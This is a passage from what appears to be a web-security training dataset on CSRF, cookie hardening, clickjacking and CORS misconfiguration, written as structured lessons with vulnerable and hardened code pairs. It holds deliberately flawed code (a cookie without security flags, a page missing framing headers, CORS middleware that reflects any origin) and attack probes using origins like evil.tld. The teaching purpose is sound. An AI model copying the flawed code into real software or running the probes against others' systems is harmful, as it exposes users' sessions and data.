        detail:
          "Many servers accept requests when the Referer header is absent so privacy-focused browsers do not break, allowing attackers to strip Referer via <meta name='referrer' content='no-referrer'>.",
        example:
          "Accepting requests with a missing `Referer` header lets any page that suppresses referrer headers bypass origin verification.",
      },
    ],
    edgeCases: [
      {
        title: "Chromium 2-Minute SameSite=Lax+POST Grace Window",
        scenario:
          "When a session cookie omits an explicit SameSite attribute, Chromium defaults it to Lax but allows cross-site POST submissions for the first 120 seconds after cookie issuance (Lax+POST) to avoid breaking SSO.",
        mitigation:
          "Always declare SameSite=Lax or SameSite=Strict explicitly on session cookies and never rely on browser defaults alone.",
        example:
          "Omitting an explicit `SameSite` attribute on `Set-Cookie` triggers a temporary cross-site POST grace window in Chromium right after login.",
      },
      {
        title: "Cross-Subdomain Cookie Poisoning Against Double-Submit CSRF",
        scenario:
          "A compromised or legacy sibling subdomain (blog.example.com) sets a cookie with Domain=.example.com, overwriting the victim's CSRF cookie with a known value for the main app.",
        mitigation:
          "Bind CSRF tokens cryptographically to the user's server session (HMAC) and prefix cookies with __Host- so subdomains cannot overwrite them.",
        example:
          "A compromised sibling subdomain setting a broad `Domain=.example.com` cookie can overwrite a stateless double-submit cookie unless `__Host-` and HMAC binding are used.",
      },
      {
        title: "Method-Override Header or Query Parameter Abuse",
        scenario:
          "A framework middleware supports ?_method=DELETE on POST requests, bypassing CSRF middleware that only inspected specific HTTP methods.",
        mitigation:
          "Disable HTTP method-override middleware unless strictly required, and apply CSRF validation uniformly across all non-idempotent handlers.",
        example:
          "Enabling method-override query parameters or `X-HTTP-Method-Override` can route requests around CSRF middleware scoped only to specific HTTP verbs.",
      },
    ],
    detection: [
      {
        source: "Reverse proxy / WAF access logs",
        signal:
          "State-changing requests (`POST`, `PUT`, `DELETE`) arriving with `Sec-Fetch-Site: cross-site` or unexpected `Origin` headers on cookie-authenticated routes.",
        example:
          "Proxy logs alert on mutating `POST` or `DELETE` requests arriving with `Sec-Fetch-Site: cross-site` against cookie-authenticated routes.",
      },
      {
        source: "Application security logs",
        signal:
          "Elevated HTTP 403/415 rejections caused by missing/invalid CSRF tokens or disallowed `text/plain` content types on JSON endpoints.",
        example:
          "Middleware telemetry records elevated HTTP `403` invalid-CSRF-token or HTTP `415` unsupported-media-type rejections on sensitive API routes.",
      },
      {
        source: "Identity / OAuth audit logs",
        signal:
          "Auth callback failures triggered by missing, replayed, or mismatched `state` parameters indicating potential login or account-linking CSRF probing.",
        example:
          "Auth telemetry flags repeated OAuth callback failures caused by missing or mismatched `state` parameters.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Run a two-origin local test harness (`localhost:3000` vs. `127.0.0.1:9999`) alongside PortSwigger CSRF labs to verify token binding, Content-Type enforcement, and SameSite behavior.",
      tools: ["Burp Suite (CSRF PoC Generator)", "Chrome DevTools", "OWASP ZAP"],
      verificationSteps: [
        "Confirm a cross-origin `text/plain` request from `127.0.0.1:9999` fails with HTTP 403/415 when `Content-Type`, `Sec-Fetch-Site`, and CSRF token checks are active.",
        "Swap CSRF tokens between two distinct authenticated test sessions and verify strict HTTP 403 rejection.",
        "Verify `Set-Cookie` headers explicitly declare `SameSite=Lax` or `Strict` so browser `Lax+POST` fallback windows never apply.",
        "Confirm OAuth/SAML callback handlers reject omitted or replayed `state` nonces.",
      ],
    },
    relatedIds: [10, 11, 12, 29],
  },
  {
    id: 10,
    slug: "10-anti-csrf-samesite-hardening",
    stageId: 1,
    title: "Anti-CSRF Tokens & SameSite Cookie Hardening",
    type: "Defensive",
    difficulty: "Foundation",
    summary:
      "Stop forged cross-site state changes. Bind a fresh Anti-CSRF token to each session, validate Fetch Metadata headers, and harden cookie flags.",
    mentalModel:
      "Anti-CSRF defense proves the request is intended. Another site can make the victim browser send cookies, but it cannot read the legitimate site's unpredictable token or forge custom headers. The Same-Origin Policy (SOP) blocks that read. Layer the defenses: session-bound tokens, `__Host-` cookies, and Sec-Fetch-Site checks. One layer can be misconfigured, the others still hold.",
    instantExamples: {
      small:
        "Issuing `__Host-sid` with `HttpOnly; Secure; SameSite=Lax; Path=/` plus `Sec-Fetch-Site` and HMAC token verification stops cross-site state changes across layers.",
      tricky:
        "A compromised sibling subdomain is `same-site` rather than `cross-site`, so `SameSite` cookies and `Sec-Fetch-Site: same-site` still pass; session-bound HMAC CSRF tokens remain essential.",
    },
    standards: [
      "OWASP ASVS 5.0 V3.5 (CSRF Defense)",
      "OWASP Top 10:2025 A01 (Broken Access Control)",
      "RFC 6265bis (Cookie Prefixes & SameSite)",
      "W3C Fetch Metadata Request Headers",
    ],
    subtopics: [
      {
        title: "Synchronizer & HMAC-Bound Double-Submit Tokens",
        explanation:
          "For stateful sessions, store or derive a CSPRNG token bound to the server session ID via HMAC-SHA256 and require it in a custom header or hidden form field verified in constant time.",
        keyMechanism:
          "Compute HMAC(serverKey, sessionId + '!' + randomNonce) so stateless double-submit tokens cannot be forged by cookie-tossing attackers.",
        example:
          "Signing `sessionId:nonce` with a server-side HMAC key and verifying with `crypto.timingSafeEqual()` ties every CSRF token to one authenticated session.",
      },
      {
        title: "Cookie Security Attributes & __Host- Prefix",
        explanation:
          "Set HttpOnly (blocks JS reads), Secure (HTTPS-only), SameSite=Lax or Strict (restricts cross-site transmission), and the __Host- name prefix (locks cookie to exact host with Path=/ and no Domain attribute).",
        keyMechanism:
          "Use Set-Cookie: __Host-sid=...; HttpOnly; Secure; SameSite=Lax; Path=/ to defeat subdomain cookie injection.",
        example:
          "Using `Set-Cookie: __Host-sid=...; HttpOnly; Secure; SameSite=Lax; Path=/` without `Domain` locks the cookie to the exact host over HTTPS.",
      },
      {
        title: "Fetch Metadata (Sec-Fetch-Site) Defense",
        explanation:
          "Modern browsers send unforgeable Sec-Fetch-Site headers (same-origin, same-site, cross-site, none). Rejecting cross-site state-changing requests blocks CSRF cleanly before business logic runs.",
        keyMechanism:
          "Deny POST/PUT/PATCH/DELETE requests when Sec-Fetch-Site === 'cross-site' unless the endpoint is an explicitly public webhook or CORS API.",
        example:
          "Rejecting non-GET requests when `req.get(\"sec-fetch-site\") === \"cross-site\"` blocks forged browser mutations before application handlers execute.",
      },
      {
        title: "Custom Headers & Strict Media Types",
        explanation:
          "Requiring application/json or a custom header (e.g., X-Requested-With / X-CSRF-Token) forces browsers into a CORS preflight OPTIONS check that fails unless CORS explicitly allows the origin.",
        keyMechanism:
          "Reject non-JSON Content-Types on JSON APIs with HTTP 415 so simple HTML forms cannot invoke the handler.",
        example:
          "Requiring `Content-Type: application/json` and an `X-CSRF-Token` header forces cross-origin browsers into a CORS preflight check.",
      },
    ],
    practicalExample: {
      title: "Implementing __Host- Session Cookies, HMAC CSRF Tokens, and Fetch Metadata Checks",
      scenario:
        "Hardening a session-authenticated Express backend against cross-site form submissions and subdomain cookie tossing.",
      vulnerableOrAttack: {
        language: "typescript",
        filename: "session-setup.vulnerable.ts",
        code: `import type { Response } from "express";

export function issueSessionCookie(res: Response, sid: string) {
  // Vulnerable: missing Secure, HttpOnly, SameSite, and __Host- prefix
  res.cookie("sid", sid, {
    domain: ".example.com", // Shared across all subdomains, including untrusted ones
    path: "/",
  });
}`,
        annotation:
          "Cookies scoped to .example.com without HttpOnly, Secure, or SameSite can be read via XSS, intercepted over HTTP, and forged across subdomains.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "csrf-hardening.safe.ts",
        code: `import crypto from "node:crypto";
import type { NextFunction, Request, Response } from "express";

const CSRF_SECRET = process.env.CSRF_HMAC_KEY!; // 32-byte key from KMS/Vault

export function issueHardenedCookie(res: Response, sid: string) {
  res.cookie("__Host-sid", sid, {
    httpOnly: true,
    secure: true,
    sameSite: "lax",
    path: "/",
  });
}

export function createCsrfToken(sessionId: string): string {
  const nonce = crypto.randomBytes(16).toString("hex");
  const sig = crypto.createHmac("sha256", CSRF_SECRET).update(\`\${sessionId}:\${nonce}\`).digest("hex");
  return \`\${nonce}.\${sig}\`;
}

export function csrfGuard(req: Request, res: Response, next: NextFunction) {
  if (["GET", "HEAD", "OPTIONS"].includes(req.method)) return next();

  if (req.get("sec-fetch-site") === "cross-site") {
    return res.status(403).json({ error: "Cross-site state change denied" });
  }

  const headerToken = req.get("x-csrf-token") ?? "";
  const [nonce, sig] = headerToken.split(".");
  if (!nonce || !sig || !req.session?.id) {
    return res.status(403).json({ error: "Missing CSRF token" });
  }

  const expected = crypto.createHmac("sha256", CSRF_SECRET).update(\`\${req.session.id}:\${nonce}\`).digest("hex");
  const sigBuf = Buffer.from(sig, "utf8");
  const expectedBuf = Buffer.from(expected, "utf8");
  const valid = sigBuf.length === expectedBuf.length && crypto.timingSafeEqual(sigBuf, expectedBuf);

  return valid ? next() : res.status(403).json({ error: "Invalid CSRF token" });
}`,
        annotation:
          "Combines __Host- strict host-locked cookies, Fetch Metadata blocking, and constant-time HMAC verification bound to the server session ID.",
      },
      walkthrough: [
        "Switch session cookies to the __Host- prefix with HttpOnly, Secure, Path=/, and explicit SameSite=Lax (or Strict for high-sensitivity actions).",
        "Add Fetch Metadata middleware that rejects cross-site mutations early while exempting explicitly public callbacks.",
        "Bind CSRF tokens to the active session ID via HMAC-SHA256 and compare signatures using timingSafeEqual.",
        "Ensure GET/HEAD/OPTIONS routes remain strictly idempotent with zero side effects.",
      ],
    },
    caveats: [
      {
        title: "SameSite=Strict breaks external login links and SSO redirects",
        detail:
          "Clicking a notification link in email or returning from an external SSO IdP will arrive without a SameSite=Strict cookie, making users appear logged out. Use SameSite=Lax for the primary session cookie and reserve Strict or step-up re-auth for high-risk actions.",
        example:
          "Following a notification link from email arrives unauthenticated when the primary session cookie uses `SameSite=Strict` instead of `SameSite=Lax`.",
      },
      {
        title: "Per-request rotating CSRF tokens break multi-tab workflows",
        detail:
          "Invalidating the CSRF token on every request causes legitimate users with two open browser tabs to fail validation in the first tab; scope tokens to the session lifetime instead.",
        example:
          "Rotating the token on every `POST` causes a second open browser tab to fail with HTTP `403` unless tokens remain valid for the session lifetime.",
      },
      {
        title: "__Host- cookies require HTTPS even in staging",
        detail:
          "Browsers silently drop Set-Cookie headers starting with __Host- over plain HTTP (except localhost in modern browsers) or if Domain= is included.",
        example:
          "A staging environment served over plain HTTP or setting `Domain=staging.example.com` causes browsers to silently discard `__Host-` cookies.",
      },
    ],
    edgeCases: [
      {
        title: "SAML / OIDC Cross-Site POST Callbacks",
        scenario:
          "An external Identity Provider posts an authentication assertion via response_mode=form_post, which arrives with Sec-Fetch-Site: cross-site and without a SameSite=Lax cookie.",
        mitigation:
          "Exempt the specific SSO callback endpoint from Sec-Fetch-Site blocking and rely on the signed/encrypted IdP assertion plus an encrypted state/nonce cookie or server-side transaction ID.",
        example:
          "An identity provider using `response_mode=form_post` triggers `Sec-Fetch-Site: cross-site`, so only that callback path should be exempted and verified via signed assertions and state.",
      },
      {
        title: "Non-Browser Clients and Mobile Apps",
        scenario:
          "Native mobile apps or CLI clients do not send Sec-Fetch-Site headers.",
        mitigation:
          "Treat missing Sec-Fetch-Site headers safely when Authorization: Bearer tokens are used, while still enforcing CSRF tokens whenever cookie authentication is used.",
        example:
          "Native mobile clients omit `Sec-Fetch-Site` headers and should authenticate with explicit `Authorization: Bearer` tokens rather than ambient cookies.",
      },
      {
        title: "Same-Site Sibling Subdomain Compromise",
        scenario:
          "An attacker controls legacy.example.com. Because legacy.example.com is same-site (not cross-site) to app.example.com, SameSite cookies and Sec-Fetch-Site: same-site still pass!",
        mitigation:
          "Rely on HMAC session-bound CSRF tokens (which legacy.example.com cannot read across origins) and separate untrusted apps onto distinct eTLD+1 domains (via the Public Suffix List).",
        example:
          "Traffic from `legacy.example.com` to `app.example.com` carries `Sec-Fetch-Site: same-site`, making origin-isolated HMAC CSRF tokens and separate eTLD+1 domains critical.",
      },
    ],
    detection: [
      {
        source: "Application middleware logs",
        signal:
          "Spikes in HTTP 403 CSRF guard denials broken down by route, `Sec-Fetch-Site` value, and session ID indicating forged-request attempts or client regressions.",
        example:
          "CSRF guard logs alert on spikes of HTTP `403` denials grouped by route and `Sec-Fetch-Site` value.",
      },
      {
        source: "Synthetic response header checks",
        signal:
          "Post-deploy monitors alerting if session `Set-Cookie` headers lose the `__Host-` prefix, `HttpOnly`, `Secure`, or explicit `SameSite` attribute.",
        example:
          "Post-deploy header monitors alert if `Set-Cookie` drops the `__Host-` prefix, `HttpOnly`, `Secure`, or explicit `SameSite` flag.",
      },
      {
        source: "Reverse proxy / WAF telemetry",
        signal:
          "Requests sending HTTP method-override headers (`X-HTTP-Method-Override`, `?_method=`) or unexpected cross-site `Origin` headers to state-changing routes.",
        example:
          "Edge logs flag unexpected `X-HTTP-Method-Override` headers or untrusted cross-site `Origin` headers on state-changing routes.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Implement `__Host-` cookies, `Sec-Fetch-Site` enforcement, and HMAC-bound CSRF tokens on a local Express or FastAPI app (`localhost`), and verify with cross-origin Playwright tests.",
      tools: ["Playwright", "Burp Suite", "Chrome DevTools Application Tab", "curl"],
      verificationSteps: [
        "Inspect `Set-Cookie` in DevTools to confirm `__Host-` prefix, `HttpOnly`, `Secure`, `SameSite=Lax`, and absence of `Domain`.",
        "Submit a cross-site form from `http://127.0.0.1:9999` to `https://localhost:3000` and verify HTTP 403 rejection.",
        "Send a malformed multi-byte UTF-8 `X-CSRF-Token` header of equal character length and confirm clean HTTP 403 (no 500 `RangeError`).",
        "Confirm opening two tabs simultaneously allows both to submit state changes cleanly with session-bound HMAC tokens.",
      ],
    },
    relatedIds: [9, 8, 28, 29],
  },
  {
    id: 11,
    slug: "11-clickjacking-frame-busting",
    stageId: 1,
    title: "Clickjacking (UI Redressing) & Frame Busting",
    type: "Both",
    difficulty: "Foundation",
    summary:
      "Test whether an attacker can embed sensitive pages in transparent or cropped iframes to hijack user clicks. Defend with Content Security Policy (CSP) frame-ancestors.",
    mentalModel:
      "Clickjacking attacks visual trust. A user believes they are clicking a harmless button on the attacker's page. A nearly invisible `<iframe>` sits above or under the cursor. That click really lands on a sensitive control on the target site, such as deleting an account, approving an OAuth app, or moving money.",
    instantExamples: {
      small:
        "Returning `Content-Security-Policy: frame-ancestors 'none'` alongside `X-Frame-Options: DENY` instructs browsers to refuse rendering the page inside any iframe.",
      tricky:
        "Legacy JavaScript frame-busting (`top.location = self.location`) fails silently whenever an embedder applies an HTML5 `sandbox` attribute without `allow-top-navigation`.",
    },
    standards: [
      "OWASP Top 10:2025 A02 (Security Misconfiguration)",
      "OWASP ASVS 5.0 V3.4.6",
      "CWE-1021 (Improper Restriction of Rendered UI Layers or Frames)",
      "W3C CSP Level 3 (frame-ancestors)",
    ],
    subtopics: [
      {
        title: "Transparent Iframe & Multi-Step Clickjacking",
        explanation:
          "Attackers load a target endpoint inside an <iframe style='opacity:0.001'> positioned directly over decoy UI buttons, tricking users into executing single-click or sequenced multi-click actions.",
        keyMechanism:
          "Align z-index and CSS pointer-events so visual decoys sit beneath an invisible interactive frame.",
        example:
          "Overlaying an unprotected settings route inside a low-opacity iframe aligns sensitive controls over decoy UI; `frame-ancestors 'none'` stops the frame from loading.",
      },
      {
        title: "Why JavaScript Frame-Busting Fails",
        explanation:
          "Legacy scripts like if (top !== self) top.location = self.location can be neutralized by loading the target inside <iframe sandbox='allow-forms allow-scripts'> (omitting allow-top-navigation) or cancelling navigation via onbeforeunload.",
        keyMechanism:
          "HTML5 iframe sandbox attributes selectively strip top-level navigation privileges from framed scripts.",
        example:
          "A sandboxed iframe that omits `allow-top-navigation` neutralizes script-based `window.top` redirects, making HTTP framing headers mandatory.",
      },
      {
        title: "CSP frame-ancestors & X-Frame-Options",
        explanation:
          "Browser-enforced HTTP response headers stop framing before rendering. CSP frame-ancestors supersedes X-Frame-Options and supports multiple explicit parent origins.",
        keyMechanism:
          "Serve Content-Security-Policy: frame-ancestors 'none' (or explicit origins) alongside X-Frame-Options: DENY for legacy clients.",
        example:
          "Setting `frame-ancestors 'self' https://partner.example.com` allows an explicit partner origin while blocking all other embedders across modern browsers.",
      },
      {
        title: "IntersectionObserver v2 & High-Risk Step-Up Friction",
        explanation:
          "For widgets that legitimately must be embedded cross-origin (such as payment buttons or OAuth prompts), browsers support IntersectionObserver v2 trackVisibility and require re-authentication or drag/confirmation dialogs.",
        keyMechanism:
          "Use trackVisibility: true to detect occlusion or transparency manipulation before activating sensitive embedded buttons.",
        example:
          "Embedded payment widgets enable `IntersectionObserver` with `trackVisibility: true` and require explicit confirmation when occlusion is detected.",
      },
    ],
    practicalExample: {
      title: "Bypassing Legacy JS Frame-Busting vs. Enforcing CSP frame-ancestors",
      scenario:
        "An account-deletion settings page relies on client-side JavaScript frame-busting instead of HTTP framing headers.",
      vulnerableOrAttack: {
        language: "http",
        filename: "delete-account.vulnerable.http",
        code: `HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
# Missing Content-Security-Policy: frame-ancestors and X-Frame-Options headers

<!doctype html>
<html>
  <head>
    <script>
      // Legacy JS frame-buster: neutralized by <iframe sandbox="allow-forms allow-scripts allow-same-origin">
      if (window.top !== window.self) { window.top.location = window.self.location; }
    </script>
  </head>
  <body><form method="POST" action="/settings/delete-account"><button>Delete Account</button></form></body>
</html>`,
        annotation:
          "Without HTTP framing headers, relying on `window.top.location` fails whenever an embedding page uses the HTML5 `sandbox` attribute without `allow-top-navigation`.",
      },
      hardenedOrDefense: {
        language: "http",
        filename: "anti-clickjacking.http",
        code: `HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Content-Security-Policy: default-src 'self'; frame-ancestors 'none'
X-Frame-Options: DENY

# For pages that MUST be embedded by a partner origin:
# Content-Security-Policy: frame-ancestors 'self' https://partner.example.com`,
        annotation:
          "CSP frame-ancestors 'none' instructs the browser to refuse rendering the document inside any frame or object element regardless of sandbox attributes.",
      },
      walkthrough: [
        "Check every HTML and sensitive OAuth/payment response for Content-Security-Policy frame-ancestors and X-Frame-Options headers.",
        "Build a local HTML harness embedding the target inside both a regular <iframe> and a <iframe sandbox='allow-forms allow-scripts'>.",
        "Verify whether cookies are sent inside the cross-origin frame (SameSite=None vs. SameSite=Lax) and whether unauthenticated click flows remain abusable.",
        "Remediate by returning frame-ancestors 'none' globally via reverse proxy or web framework middleware, allowing exceptions only per route.",
      ],
    },
    caveats: [
      {
        title: "X-Frame-Options: ALLOW-FROM is deprecated and ignored",
        detail:
          "Modern Chromium, Firefox, and Safari ignore X-Frame-Options: ALLOW-FROM entirely. Whenever multi-origin embedding is required, use CSP frame-ancestors.",
        example:
          "Relying on `X-Frame-Options: ALLOW-FROM` leaves modern browsers unprotected because they ignore the directive; use CSP `frame-ancestors` instead.",
      },
      {
        title: "Setting framing headers only on login pages misses post-login actions",
        detail:
          "Attackers target authenticated settings, API key generation, and OAuth consent screens; framing protection must cover every HTML route.",
        example:
          "Protecting `/login` while omitting `frame-ancestors` on `/settings/api-keys` leaves authenticated account controls open to UI redressing.",
      },
      {
        title: "SameSite=Lax only hides authenticated state in frames, not public workflows",
        detail:
          "While SameSite=Lax prevents session cookies from traveling inside cross-origin iframes, unauthenticated state changes (e.g., newsletter abuse, OAuth start, or cookie-less flows) or SameSite=None SSO apps remain vulnerable.",
        example:
          "Apps configured with `SameSite=None` for SSO or public action flows remain frameable unless `frame-ancestors` is sent on every HTML response.",
      },
    ],
    edgeCases: [
      {
        title: "Window-Positioning Clickjacking Without Iframes (Popup Redressing)",
        scenario:
          "When frame-ancestors 'none' blocks iframes, an attacker opens an OAuth consent window via window.open() positioned beneath a timed game click, switching focus milliseconds before the user clicks.",
        mitigation:
          "Add short interaction cooldowns (e.g., 500ms disabled state on newly focused OAuth Allow buttons) and require explicit consent confirmation.",
        example:
          "Adding a `500ms` focus cooldown on OAuth `Allow` buttons prevents rapid popup-focus clicks even when `frame-ancestors 'none'` blocks iframes.",
      },
      {
        title: "Drag-and-Drop Data Exfiltration",
        scenario:
          "An attacker frames a page containing secrets or form inputs and tricks the user into dragging a decoy slider that actually selects and drops text across frames.",
        mitigation:
          "Enforce frame-ancestors 'none' on all pages displaying user secrets or tokens.",
        example:
          "Blocking cross-origin framing with `frame-ancestors 'none'` prevents hidden frames from capturing text dragged across UI elements.",
      },
      {
        title: "Reverse Proxy Overwriting App CSP Headers",
        scenario:
          "The application sets frame-ancestors 'none', but an ingress NGINX/CDN rule adds a second generic Content-Security-Policy header or strips it on error pages (404/500).",
        mitigation:
          "Inject framing headers centrally at the edge gateway/ingress for all status codes (including 4xx/5xx) and audit live headers via curl.",
        example:
          "An ingress proxy that strips or replaces `Content-Security-Policy` on `404` or `500` error pages can accidentally reopen framing unless headers are enforced centrally.",
      },
    ],
    detection: [
      {
        source: "CSP violation reports",
        signal:
          "Browser reports recording `frame-ancestors` violations that reveal external origins attempting to embed protected application routes.",
        example:
          "Violation telemetry records a `frame-ancestors` report naming the external origin that attempted to embed a protected route.",
      },
      {
        source: "DAST / HTTP header compliance scans",
        signal:
          "Automated checks alerting when HTML responses (including 4xx/5xx error pages and OAuth consent pages) omit `frame-ancestors` or `X-Frame-Options`.",
        example:
          "Scheduled header audits alert when any HTML response or error page lacks `frame-ancestors` or `X-Frame-Options`.",
      },
      {
        source: "Reverse proxy / ingress config audits",
        signal:
          "CI/IaC drift alerts when NGINX, Envoy, or CDN rules strip or duplicate `Content-Security-Policy` headers.",
        example:
          "IaC policy checks flag NGINX or CDN config changes that drop or duplicate `Content-Security-Policy` headers.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Host a local test app on `localhost:3000` and a separate framing test harness on `127.0.0.1:9999` to compare legacy JS frame-busting against HTTP `frame-ancestors` enforcement.",
      tools: ["Burp Clickbandit", "Chrome DevTools", "curl", "Nuclei"],
      verificationSteps: [
        "Confirm a local sandboxed iframe (`sandbox=\"allow-forms allow-scripts allow-same-origin\"`) renders the unprotected `localhost` route despite JS frame-busting.",
        "Add `Content-Security-Policy: frame-ancestors 'none'` and `X-Frame-Options: DENY` and verify headers with `curl -I`.",
        "Reload the local test harness and verify the browser blocks rendering with a CSP `frame-ancestors` console error.",
        "Check 404/500 error responses and OAuth/settings routes with `curl -I` to confirm framing headers apply uniformly across all status codes.",
      ],
    },
    relatedIds: [8, 9, 10, 64],
  },
  {
    id: 12,
    slug: "12-cors-exploitation-origin-restriction",
    stageId: 1,
    title: "CORS Misconfiguration Exploitation & Origin Restriction",
    type: "Both",
    difficulty: "Intermediate",
    summary:
      "Detect permissive Cross-Origin Resource Sharing (CORS) policies that leak logged-in responses to untrusted sites. Restrict origins with exact allowlists.",
    mentalModel:
      "The browser's Same-Origin Policy (SOP) lets a malicious site send cross-site requests. The browser also hides the response body from that site's JavaScript. CORS relaxes this hiding through the `Access-Control-Allow-Origin` (ACAO) header. If an API copies the untrusted `Origin` header back, or accepts the value `null` together with `Access-Control-Allow-Credentials: true`, any external site can read private responses from the victim's browser.",
    instantExamples: {
      small:
        "Validating `req.get(\"origin\")` against an exact `ALLOWED_ORIGINS` `Set` and calling `res.vary(\"Origin\")` stops untrusted sites from reading credentialed API responses.",
      tricky:
        "Allowing `Origin: null` with `Access-Control-Allow-Credentials: true` for local testing lets sandboxed iframes on any website read authenticated API data.",
    },
    standards: [
      "OWASP Top 10:2025 A01 / A02",
      "OWASP ASVS 5.0 V3.4.2",
      "CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)",
      "WHATWG Fetch Standard (CORS)",
    ],
    subtopics: [
      {
        title: "Arbitrary Origin Reflection with Credentials",
        explanation:
          "To work around the spec rule barring ACAO: * with Access-Control-Allow-Credentials: true, developers often echo req.headers.origin directly back in ACAO, allowing any attacker origin to read authenticated data.",
        keyMechanism:
          "Send Origin: https://attacker.tld with session cookies; if ACAO echoes https://attacker.tld and ACAC is true, read-access SOP is broken.",
        example:
          "Echoing `req.headers.origin` directly into `Access-Control-Allow-Origin` alongside `Access-Control-Allow-Credentials: true` disables Same-Origin read isolation for every website.",
      },
      {
        title: "Origin: null and Sandboxed Iframe Exploitation",
        explanation:
          "If an API allows Origin: null with credentials (often added for local file:// testing), an attacker executes fetch() inside a <iframe sandbox='allow-scripts'> which browsers always send with Origin: null.",
        keyMechanism:
          "Sandboxed iframes without allow-same-origin generate Origin: null requests that bypass host checks.",
        example:
          "Because a sandboxed iframe without `allow-same-origin` emits `Origin: null`, never add `null` to a credentialed CORS allowlist.",
      },
      {
        title: "Flawed Substring and Regex Origin Checks",
        explanation:
          "Regex patterns missing anchors or dot escaping (e.g., /example\\.com$/ or origin.startsWith('https://app.example.com')) match attackerexample.com, app.example.com.evil.tld, or unescaped characters.",
        keyMechanism:
          "Test prefix/suffix domains (target.com.evil.tld, eviltarget.com) and unescaped dots (targetXcom).",
        example:
          "Using `origin.startsWith()` or an unanchored regex matches lookalike hostnames; exact `Set.has(origin)` lookup eliminates substring and dot-escaping mistakes.",
      },
      {
        title: "Exact Origin Allowlisting & Vary: Origin",
        explanation:
          "Safe authenticated CORS checks the incoming Origin against an immutable Set of exact scheme+host+port strings and always emits Vary: Origin so shared caches never serve one origin's ACAO header to another.",
        keyMechanism:
          "Use exact string Set membership (NEVER regex substring checks) and disable credentials when ACAO: * is used for public assets.",
        example:
          "Calling `res.vary(\"Origin\")` ensures shared caches key responses per origin without overwriting existing `Vary` values like `Accept-Encoding`.",
      },
    ],
    practicalExample: {
      title: "Exploiting Regex/Null CORS Reflection vs. Exact Origin Set Allowlisting",
      scenario:
        "A fintech API returns user profile and API key metadata over GET /api/me using cookie authentication.",
      vulnerableOrAttack: {
        language: "typescript",
        filename: "cors-weak.vulnerable.ts",
        code: `import type { NextFunction, Request, Response } from "express";

export function weakCorsMiddleware(req: Request, res: Response, next: NextFunction) {
  const origin = req.get("origin");
  // Vulnerable 1: Reflects any Origin (including Origin: null from sandboxed iframes)
  // Vulnerable 2: Combines arbitrary reflection with credentials and omits Vary: Origin
  if (origin) {
    res.setHeader("Access-Control-Allow-Origin", origin);
    res.setHeader("Access-Control-Allow-Credentials", "true");
  }
  return next();
}`,
        annotation:
          "Echoing any `Origin` header (including `null` from sandboxed iframes) alongside `Access-Control-Allow-Credentials: true` lets untrusted sites read authenticated responses, while omitting `Vary: Origin` risks cache poisoning.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "cors-allowlist.safe.ts",
        code: `import type { NextFunction, Request, Response } from "express";

const ALLOWED_ORIGINS = new Set<string>([
  "https://app.example.internal",
  "https://admin.example.internal",
]);

export function strictCorsMiddleware(req: Request, res: Response, next: NextFunction) {
  const origin = req.get("origin");
  // Append Origin to Vary without clobbering existing headers like Accept-Encoding
  res.vary("Origin");

  if (origin && ALLOWED_ORIGINS.has(origin)) {
    res.setHeader("Access-Control-Allow-Origin", origin);
    res.setHeader("Access-Control-Allow-Credentials", "true");
    res.setHeader("Access-Control-Allow-Methods", "GET, POST, PUT, DELETE, OPTIONS");
    res.setHeader("Access-Control-Allow-Headers", "Content-Type, Authorization, X-CSRF-Token");
    res.setHeader("Access-Control-Max-Age", "600");
  }

  if (req.method === "OPTIONS") {
    return res.sendStatus(204);
  }
  return next();
}`,
        annotation:
          "Exact `Set` lookup rejects `Origin: null`, HTTP downgrade origins, and lookalike domains, while `res.vary(\"Origin\")` preserves existing `Vary` values and prevents CDN header poisoning.",
      },
      walkthrough: [
        "Test endpoints with Origin: https://evil.tld, Origin: null, Origin: http://app.target.tld, and Origin: https://app.target.tld.evil.tld.",
        "Inspect responses for Access-Control-Allow-Origin echoing the probe alongside Access-Control-Allow-Credentials: true.",
        "Remember that CORS only protects browser reads; test whether state changes still occur without preflight (CSRF).",
        "Replace dynamic regexes with an exact Set of HTTPS origins and verify Vary: Origin is emitted on every response.",
      ],
    },
    caveats: [
      {
        title: "CORS is NOT a server-side access control or CSRF defense",
        detail:
          "A server refusing ACAO still executes simple requests (GET, form POST) unless CSRF defenses exist, and non-browser clients (curl, Python) ignore CORS completely.",
        example:
          "Denying `Access-Control-Allow-Origin` only hides the response from browser JS; simple cross-site requests still execute on the server without CSRF controls.",
      },
      {
        title: "Wildcard subdomain trust amplifies single-subdomain XSS or takeover",
        detail:
          "Allowing *.example.com means an XSS flaw on a legacy marketing blog or an unclaimed SaaS CNAME takeover grants full read access to the primary application API.",
        example:
          "Matching `*.example.com` in CORS lets a compromised legacy subdomain read credentialed responses from `api.example.com`; pin exact origins.",
      },
      {
        title: "Missing Vary: Origin causes CDN cache poisoning",
        detail:
          "If a CDN caches an API response containing ACAO: https://attacker.tld (or an unauthorized origin) without Vary: Origin, legitimate users receive broken CORS headers or exposed endpoints.",
        example:
          "Omitting `Vary: Origin` lets a CDN cache one origin's CORS header and serve it to other origins, breaking clients or exposing access.",
      },
    ],
    edgeCases: [
      {
        title: "Unescaped Dot in Origin Regex",
        scenario:
          "A config checks /^https:\\/\\/app.example.com$/ without escaping dots, allowing https://appXexample.com registered by an attacker to read authenticated responses.",
        mitigation:
          "Avoid regexes entirely for origin allowlists; use exact string Sets or parse with new URL() and compare exact .protocol and .hostname.",
        example:
          "An unescaped `.` in an origin regex matches any character in that position; compare exact `scheme + host + port` strings from a static `Set` instead.",
      },
      {
        title: "Pre-Authentication vs. Credentialed CORS on Mixed Endpoints",
        scenario:
          "Public endpoints return Access-Control-Allow-Origin: * cleanly, while authenticated endpoints share global middleware that accidentally enables Access-Control-Allow-Credentials: true globally.",
        mitigation:
          "Apply credentialed CORS strictly to specific origin allowlists and keep public unauthenticated endpoints isolated with ACAO: * and no credentials flag.",
        example:
          "Sharing one global CORS middleware between public `ACAO: *` assets and cookie-authenticated routes risks enabling credentials on unintended paths.",
      },
      {
        title: "Preflight Cache (Access-Control-Max-Age) Delaying Revocation",
        scenario:
